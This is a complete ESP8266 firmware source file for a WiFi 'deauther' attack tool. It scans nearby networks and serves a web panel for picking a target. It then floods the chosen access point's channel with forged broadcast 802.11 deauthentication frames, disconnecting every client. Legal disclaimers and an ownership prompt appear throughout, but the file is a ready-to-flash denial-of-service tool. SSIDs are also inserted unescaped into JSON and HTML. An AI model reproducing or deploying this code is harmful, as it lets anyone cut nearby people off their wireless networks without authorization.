#include <ESP8266WiFi.h>
#include <ESP8266WebServer.h>

extern "C" {
  #include <user_interface.h>
}

// ==========================================
// LEGAL WARNING
// ==========================================
// This code is for EDUCATIONAL PURPOSES ONLY.
// Using this on networks you do not own or have
// authorization to test is ILLEGAL.
// USE AT YOUR OWN RISK AND RESPONSIBILITY.
// ==========================================

// ==========================================
// Configuration
// ==========================================
const char* ap_ssid = "ESP8266-Deauther";
const char* ap_password = "deauther123";

// ==========================================
// Global Variables
// ==========================================
ESP8266WebServer server(80);

// Attack state
bool attacking = false;
String targetSSID = "";
uint8_t targetBSSID[6] = {0};
uint8_t targetChannel = 1;
uint32_t packetsSent = 0;

// Network scan results
struct NetworkInfo {
  String ssid;
  uint8_t bssid[6];
  int32_t rssi;
  uint8_t channel;
  uint8_t encryption;
};

std::vector<NetworkInfo> networks;

// ==========================================
// 802.11 Packet Structures
// ==========================================

// Deauthentication frame structure
uint8_t deauthPacket[26] = {
  /*  0 - 1  */ 0xC0, 0x00,                         // Type/Subtype: Deauthentication (0xC0)
  /*  2 - 3  */ 0x00, 0x00,                         // Duration
  /*  4 - 9  */ 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // Destination: Broadcast
  /* 10 - 15 */ 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Source: AP BSSID (will be set)
  /* 16 - 21 */ 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // BSSID: AP BSSID (will be set)
  /* 22 - 23 */ 0x00, 0x00,                         // Sequence number (will be set)
  /* 24 - 25 */ 0x07, 0x00                          // Reason code: Class 3 frame from non-associated STA
};

// ==========================================
// Utility Functions
// ==========================================

// Convert MAC address to string
String macToString(const uint8_t* mac) {
  char buf[18];
  snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X",
           mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
  return String(buf);
}

// Convert string to MAC address
void stringToMac(String macStr, uint8_t* mac) {
  sscanf(macStr.c_str(), "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
         &mac[0], &mac[1], &mac[2], &mac[3], &mac[4], &mac[5]);
}

// Get encryption type as string
String getEncryptionType(uint8_t encType) {
  switch (encType) {
    case ENC_TYPE_NONE: return "Open";
    case ENC_TYPE_WEP: return "WEP";
    case ENC_TYPE_TKIP: return "WPA";
    case ENC_TYPE_CCMP: return "WPA2";
    case ENC_TYPE_AUTO: return "WPA/WPA2";
    default: return "Unknown";
  }
}

// ==========================================
// WiFi Scanning
// ==========================================

void scanNetworks() {
  Serial.println("Scanning networks...");
  networks.clear();
  
  int n = WiFi.scanNetworks(false, true); // async=false, show_hidden=true
  
  Serial.printf("Found %d networks\n", n);
  
  for (int i = 0; i < n; i++) {
    NetworkInfo net;
    net.ssid = WiFi.SSID(i);
    memcpy(net.bssid, WiFi.BSSID(i), 6);
    net.rssi = WiFi.RSSI(i);
    net.channel = WiFi.channel(i);
    net.encryption = WiFi.encryptionType(i);
    
    networks.push_back(net);
    
    Serial.printf("%d: %s (%s) Ch:%d RSSI:%d %s\n",
                  i, net.ssid.c_str(), macToString(net.bssid).c_str(),
                  net.channel, net.rssi, getEncryptionType(net.encryption).c_str());
  }
}

// ==========================================
// Deauth Attack Functions
// ==========================================

void sendDeauthPacket() {
  if (!attacking) return;
  
  // Set BSSID (source and BSSID fields)
  memcpy(&deauthPacket[10], targetBSSID, 6);
  memcpy(&deauthPacket[16], targetBSSID, 6);
  
  // Set sequence number (increments)
  deauthPacket[22] = packetsSent & 0xFF;
  deauthPacket[23] = (packetsSent >> 8) & 0xFF;
  
  // Send packet
  wifi_send_pkt_freedom(deauthPacket, sizeof(deauthPacket), 0);
  
  packetsSent++;
  
  if (packetsSent % 100 == 0) {
    Serial.printf("Packets sent: %d\n", packetsSent);
  }
}

void startAttack() {
  if (targetBSSID[0] == 0 && targetBSSID[1] == 0 && 
      targetBSSID[2] == 0 && targetBSSID[3] == 0 &&
      targetBSSID[4] == 0 && targetBSSID[5] == 0) {
    Serial.println("No target selected!");
    return;
  }
  
  attacking = true;
  packetsSent = 0;
  
  // Set channel
  wifi_set_channel(targetChannel);
  
  Serial.println("========================================");
  Serial.println("⚠️  ATTACK STARTED  ⚠️");
  Serial.println("========================================");
  Serial.printf("Target: %s\n", targetSSID.c_str());
  Serial.printf("BSSID: %s\n", macToString(targetBSSID).c_str());
  Serial.printf("Channel: %d\n", targetChannel);
  Serial.println("========================================");
  Serial.println("REMINDER: Only use on networks you own!");
  Serial.println("========================================");
}

void stopAttack() {
  attacking = false;
  Serial.println("Attack stopped");
  Serial.printf("Total packets sent: %d\n", packetsSent);
}

// ==========================================
// Web Server Handlers
// ==========================================

void handleRoot() {
  String html = R"rawliteral(
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>ESP8266 Deauther</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        
        body {
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            min-height: 100vh;
            padding: 20px;
            color: #333;
        }
        
        .container {
            max-width: 900px;
            margin: 0 auto;
        }
        
        .warning {
            background: #ff4444;
            color: white;
            padding: 20px;
            border-radius: 10px;
            margin-bottom: 20px;
            box-shadow: 0 4px 6px rgba(0,0,0,0.1);
            animation: pulse 2s infinite;
        }
        
        @keyframes pulse {
            0%, 100% { opacity: 1; }
            50% { opacity: 0.8; }
        }
        
        .warning h2 {
            margin-bottom: 10px;
            font-size: 24px;
        }
        
        .warning p {
            line-height: 1.6;
        }
        
        .card {
            background: white;
            border-radius: 15px;
            padding: 25px;
            margin-bottom: 20px;
            box-shadow: 0 10px 30px rgba(0,0,0,0.2);
        }
        
        h1 {
            color: white;
            text-align: center;
            margin-bottom: 30px;
            font-size: 36px;
            text-shadow: 2px 2px 4px rgba(0,0,0,0.3);
        }
        
        h2 {
            color: #667eea;
            margin-bottom: 15px;
            font-size: 22px;
        }
        
        .btn {
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: white;
            border: none;
            padding: 12px 30px;
            border-radius: 25px;
            cursor: pointer;
            font-size: 16px;
            font-weight: bold;
            transition: all 0.3s ease;
            box-shadow: 0 4px 15px rgba(102, 126, 234, 0.4);
        }
        
        .btn:hover {
            transform: translateY(-2px);
            box-shadow: 0 6px 20px rgba(102, 126, 234, 0.6);
        }
        
        .btn:active {
            transform: translateY(0);
        }
        
        .btn-danger {
            background: linear-gradient(135deg, #ff4444 0%, #cc0000 100%);
            box-shadow: 0 4px 15px rgba(255, 68, 68, 0.4);
        }
        
        .btn-danger:hover {
            box-shadow: 0 6px 20px rgba(255, 68, 68, 0.6);
        }
        
        .btn-success {
            background: linear-gradient(135deg, #00C851 0%, #007E33 100%);
            box-shadow: 0 4px 15px rgba(0, 200, 81, 0.4);
        }
        
        .btn-success:hover {
            box-shadow: 0 6px 20px rgba(0, 200, 81, 0.6);
        }
        
        .btn:disabled {
            opacity: 0.5;
            cursor: not-allowed;
            transform: none;
        }
        
        .controls {
            display: flex;
            gap: 10px;
            flex-wrap: wrap;
            margin-bottom: 20px;
        }
        
        .status {
            padding: 15px;
            background: #f0f0f0;
            border-radius: 10px;
            margin-bottom: 20px;
        }
        
        .status-item {
            display: flex;
            justify-content: space-between;
            margin-bottom: 8px;
            padding: 8px;
            background: white;
            border-radius: 5px;
        }
        
        .status-item:last-child {
            margin-bottom: 0;
        }
        
        .status-label {
            font-weight: bold;
            color: #667eea;
        }
        
        .network-table {
            width: 100%;
            border-collapse: collapse;
            margin-top: 15px;
        }
        
        .network-table th {
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: white;
            padding: 12px;
            text-align: left;
            font-weight: bold;
        }
        
        .network-table td {
            padding: 12px;
            border-bottom: 1px solid #e0e0e0;
        }
        
        .network-table tr:hover {
            background: #f5f5f5;
            cursor: pointer;
        }
        
        .network-table tr.selected {
            background: #e3f2fd;
        }
        
        .signal-strength {
            display: inline-block;
            padding: 4px 8px;
            border-radius: 4px;
            font-size: 12px;
            font-weight: bold;
        }
        
        .signal-excellent { background: #00C851; color: white; }
        .signal-good { background: #ffbb33; color: white; }
        .signal-fair { background: #ff8800; color: white; }
        .signal-poor { background: #ff4444; color: white; }
        
        .loading {
            text-align: center;
            padding: 20px;
            color: #667eea;
            font-size: 18px;
        }
        
        .spinner {
            border: 4px solid #f3f3f3;
            border-top: 4px solid #667eea;
            border-radius: 50%;
            width: 40px;
            height: 40px;
            animation: spin 1s linear infinite;
            margin: 20px auto;
        }
        
        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
        
        .attack-active {
            animation: blink 1s infinite;
        }
        
        @keyframes blink {
            0%, 50%, 100% { opacity: 1; }
            25%, 75% { opacity: 0.5; }
        }
        
        @media (max-width: 600px) {
            .controls {
                flex-direction: column;
            }
            
            .btn {
                width: 100%;
            }
            
            .network-table {
                font-size: 14px;
            }
            
            .network-table th,
            .network-table td {
                padding: 8px 4px;
            }
        }
    </style>
</head>
<body>
    <div class="container">
        <h1>🛡️ ESP8266 WiFi Deauther</h1>
        
        <div class="warning">
            <h2>⚠️ LEGAL WARNING ⚠️</h2>
            <p><strong>EDUCATIONAL USE ONLY!</strong> Using this tool on networks you do not own or have authorization to test is ILLEGAL and may result in criminal prosecution.</p>
            <p><strong>USE ONLY ON YOUR OWN NETWORKS!</strong></p>
        </div>
        
        <div class="card">
            <h2>📊 Status</h2>
            <div class="status">
                <div class="status-item">
                    <span class="status-label">Attack Status:</span>
                    <span id="attackStatus">Idle</span>
                </div>
                <div class="status-item">
                    <span class="status-label">Target Network:</span>
                    <span id="targetNetwork">None</span>
                </div>
                <div class="status-item">
                    <span class="status-label">Packets Sent:</span>
                    <span id="packetCount">0</span>
                </div>
            </div>
        </div>
        
        <div class="card">
            <h2>🎯 Controls</h2>
            <div class="controls">
                <button class="btn" onclick="scanNetworks()">🔍 Scan Networks</button>
                <button class="btn btn-success" id="startBtn" onclick="startAttack()" disabled>▶️ Start Attack</button>
                <button class="btn btn-danger" id="stopBtn" onclick="stopAttack()" disabled>⏹️ Stop Attack</button>
            </div>
        </div>
        
        <div class="card">
            <h2>📡 Networks</h2>
            <div id="networksContainer">
                <p style="color: #999; text-align: center;">Click "Scan Networks" to discover WiFi networks</p>
            </div>
        </div>
    </div>
    
    <script>
        let selectedBSSID = '';
        let selectedSSID = '';
        let selectedChannel = 1;
        let statusInterval = null;
        
        function scanNetworks() {
            document.getElementById('networksContainer').innerHTML = '<div class="loading"><div class="spinner"></div>Scanning networks...</div>';
            
            fetch('/scan')
                .then(response => response.json())
                .then(data => {
                    displayNetworks(data.networks);
                })
                .catch(error => {
                    console.error('Error:', error);
                    document.getElementById('networksContainer').innerHTML = '<p style="color: red;">Error scanning networks</p>';
                });
        }
        
        function displayNetworks(networks) {
            if (networks.length === 0) {
                document.getElementById('networksContainer').innerHTML = '<p style="color: #999;">No networks found</p>';
                return;
            }
            
            let html = '<table class="network-table">';
            html += '<tr><th>SSID</th><th>BSSID</th><th>Channel</th><th>RSSI</th><th>Security</th></tr>';
            
            networks.forEach(net => {
                let signalClass = 'signal-poor';
                if (net.rssi > -50) signalClass = 'signal-excellent';
                else if (net.rssi > -60) signalClass = 'signal-good';
                else if (net.rssi > -70) signalClass = 'signal-fair';
                
                html += `<tr onclick="selectNetwork('${net.bssid}', '${net.ssid}', ${net.channel})">`;
                html += `<td><strong>${net.ssid || '(Hidden)'}</strong></td>`;
                html += `<td>${net.bssid}</td>`;
                html += `<td>${net.channel}</td>`;
                html += `<td><span class="signal-strength ${signalClass}">${net.rssi} dBm</span></td>`;
                html += `<td>${net.encryption}</td>`;
                html += '</tr>';
            });
            
            html += '</table>';
            document.getElementById('networksContainer').innerHTML = html;
        }
        
        function selectNetwork(bssid, ssid, channel) {
            selectedBSSID = bssid;
            selectedSSID = ssid || '(Hidden)';
            selectedChannel = channel;
            
            document.getElementById('targetNetwork').textContent = `${selectedSSID} (${bssid})`;
            document.getElementById('startBtn').disabled = false;
            
            // Highlight selected row
            document.querySelectorAll('.network-table tr').forEach(row => {
                row.classList.remove('selected');
            });
            event.currentTarget.classList.add('selected');
        }
        
        function startAttack() {
            if (!selectedBSSID) {
                alert('Please select a target network first!');
                return;
            }
            
            if (!confirm(`⚠️ WARNING ⚠️\n\nYou are about to start a deauthentication attack on:\n${selectedSSID}\n\nThis is ONLY legal on networks you own or have authorization to test.\n\nDo you confirm this is YOUR network?`)) {
                return;
            }
            
            fetch('/attack/start', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({
                    bssid: selectedBSSID,
                    ssid: selectedSSID,
                    channel: selectedChannel
                })
            })
            .then(response => response.json())
            .then(data => {
                if (data.success) {
                    document.getElementById('attackStatus').textContent = '🔴 ATTACKING';
                    document.getElementById('attackStatus').classList.add('attack-active');
                    document.getElementById('startBtn').disabled = true;
                    document.getElementById('stopBtn').disabled = false;
                    
                    // Start status updates
                    statusInterval = setInterval(updateStatus, 1000);
                }
            });
        }
        
        function stopAttack() {
            fetch('/attack/stop', {method: 'POST'})
                .then(response => response.json())
                .then(data => {
                    if (data.success) {
                        document.getElementById('attackStatus').textContent = 'Idle';
                        document.getElementById('attackStatus').classList.remove('attack-active');
                        document.getElementById('startBtn').disabled = false;
                        document.getElementById('stopBtn').disabled = true;
                        
                        // Stop status updates
                        if (statusInterval) {
                            clearInterval(statusInterval);
                            statusInterval = null;
                        }
                    }
                });
        }
        
        function updateStatus() {
            fetch('/status')
                .then(response => response.json())
                .then(data => {
                    document.getElementById('packetCount').textContent = data.packets;
                    if (!data.attacking && statusInterval) {
                        stopAttack();
                    }
                });
        }
        
        // Update status on page load
        updateStatus();
    </script>
</body>
</html>
)rawliteral";
  
  server.send(200, "text/html", html);
}

void handleScan() {
  scanNetworks();
  
  String json = "{\"networks\":[";
  
  for (size_t i = 0; i < networks.size(); i++) {
    if (i > 0) json += ",";
    
    json += "{";
    json += "\"ssid\":\"" + networks[i].ssid + "\",";
    json += "\"bssid\":\"" + macToString(networks[i].bssid) + "\",";
    json += "\"rssi\":" + String(networks[i].rssi) + ",";
    json += "\"channel\":" + String(networks[i].channel) + ",";
    json += "\"encryption\":\"" + getEncryptionType(networks[i].encryption) + "\"";
    json += "}";
  }
  
  json += "]}";
  
  server.send(200, "application/json", json);
}

void handleAttackStart() {
  if (server.hasArg("plain")) {
    String body = server.arg("plain");
    
    // Parse JSON manually (simple parsing)
    int bssidStart = body.indexOf("\"bssid\":\"") + 9;
    int bssidEnd = body.indexOf("\"", bssidStart);
    String bssidStr = body.substring(bssidStart, bssidEnd);
    
    int ssidStart = body.indexOf("\"ssid\":\"") + 8;
    int ssidEnd = body.indexOf("\"", ssidStart);
    targetSSID = body.substring(ssidStart, ssidEnd);
    
    int channelStart = body.indexOf("\"channel\":") + 10;
    int channelEnd = body.indexOf("}", channelStart);
    targetChannel = body.substring(channelStart, channelEnd).toInt();
    
    stringToMac(bssidStr, targetBSSID);
    
    startAttack();
    
    server.send(200, "application/json", "{\"success\":true}");
  } else {
    server.send(400, "application/json", "{\"success\":false,\"error\":\"No data\"}");
  }
}

void handleAttackStop() {
  stopAttack();
  server.send(200, "application/json", "{\"success\":true}");
}

void handleStatus() {
  String json = "{";
  json += "\"attacking\":" + String(attacking ? "true" : "false") + ",";
  json += "\"packets\":" + String(packetsSent);
  json += "}";
  
  server.send(200, "application/json", json);
}

// ==========================================
// Setup
// ==========================================

void setup() {
  Serial.begin(115200);
  delay(100);
  
  Serial.println("\n\n");
  Serial.println("========================================");
  Serial.println("   ESP8266 WiFi Deauther");
  Serial.println("   EDUCATIONAL USE ONLY");
  Serial.println("========================================");
  Serial.println();
  
  // Set WiFi mode to AP + STA
  WiFi.mode(WIFI_AP_STA);
  
  // Create Access Point
  WiFi.softAP(ap_ssid, ap_password);
  
  IPAddress IP = WiFi.softAPIP();
  Serial.print("AP IP address: ");
  Serial.println(IP);
  Serial.printf("SSID: %s\n", ap_ssid);
  Serial.printf("Password: %s\n", ap_password);
  Serial.println();
  
  // Setup web server routes
  server.on("/", handleRoot);
  server.on("/scan", handleScan);
  server.on("/attack/start", HTTP_POST, handleAttackStart);
  server.on("/attack/stop", HTTP_POST, handleAttackStop);
  server.on("/status", handleStatus);
  
  server.begin();
  Serial.println("Web server started");
  Serial.println("Connect to the AP and navigate to http://192.168.4.1");
  Serial.println();
  Serial.println("========================================");
  Serial.println("⚠️  LEGAL REMINDER  ⚠️");
  Serial.println("Only use on networks you own!");
  Serial.println("========================================");
  Serial.println();
}

// ==========================================
// Loop
// ==========================================

void loop() {
  server.handleClient();
  
  // Send deauth packets if attacking
  if (attacking) {
    sendDeauthPacket();
    delay(1); // Small delay between packets
  }
}
